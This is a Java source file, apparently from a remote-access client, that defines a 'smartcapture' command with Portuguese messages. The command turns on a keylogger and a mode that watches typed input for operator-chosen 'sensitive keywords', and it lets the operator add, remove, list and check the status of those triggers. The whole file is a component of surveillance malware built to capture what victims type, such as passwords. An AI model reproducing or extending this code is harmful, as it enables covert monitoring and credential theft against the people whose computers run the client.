package br.com.introcdc.connect.client.commands.message;
/*
 * Written by IntroCDC, Bruno Coêlho
 */

import br.com.introcdc.connect.client.command.ClientCommand;
import br.com.introcdc.connect.client.components.ClientKeyLoggerComponents;

import java.util.List;

public class ClientCommandSmartCapture extends ClientCommand {

    public ClientCommandSmartCapture() {
        super("smartcapture", "smartcap");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (input.isEmpty()) {
            if (ClientKeyLoggerComponents.SMART_CAPTURE) {
                ClientKeyLoggerComponents.SMART_CAPTURE = false;
                msg("Smart Capture desativado!");
            } else {
                if (!ClientKeyLoggerComponents.KEY_LOGGER) {
                    ClientKeyLoggerComponents.KEY_LOGGER = true;
                    msg("Keylogger ativado automaticamente para Smart Capture.");
                }
                ClientKeyLoggerComponents.SMART_CAPTURE = true;
                msg("Smart Capture ativado! Monitorando keywords sensíveis.");
            }
            return;
        }

        String[] parts = input.split(" ", 2);
        String action = parts[0].toLowerCase();

        if (action.equals("add") && parts.length > 1) {
            String keyword = parts[1].trim().toLowerCase();
            ClientKeyLoggerComponents.addTriggerKeyword(keyword);
            msg("Keyword adicionada: '" + keyword + "'");
        } else if (action.equals("remove") && parts.length > 1) {
            String keyword = parts[1].trim().toLowerCase();
            if (ClientKeyLoggerComponents.removeTriggerKeyword(keyword)) {
                msg("Keyword removida: '" + keyword + "'");
            } else {
                msg("Keyword não encontrada: '" + keyword + "'");
            }
        } else if (action.equals("list")) {
            List<String> keywords = ClientKeyLoggerComponents.getTriggerKeywords();
            StringBuilder sb = new StringBuilder("Keywords monitoradas (" + keywords.size() + "):\n");
            for (String kw : keywords) {
                sb.append("  - ").append(kw).append("\n");
            }
            msg(sb.toString());
        } else if (action.equals("status")) {
            msg("Smart Capture: " + (ClientKeyLoggerComponents.SMART_CAPTURE ? "ATIVO" : "INATIVO")
                    + " | Keylogger: " + (ClientKeyLoggerComponents.KEY_LOGGER ? "ATIVO" : "INATIVO")
                    + " | Keywords: " + ClientKeyLoggerComponents.getTriggerKeywords().size());
        } else {
            msg("Uso: smartcapture [add <keyword>|remove <keyword>|list|status]");
        }
    }

}
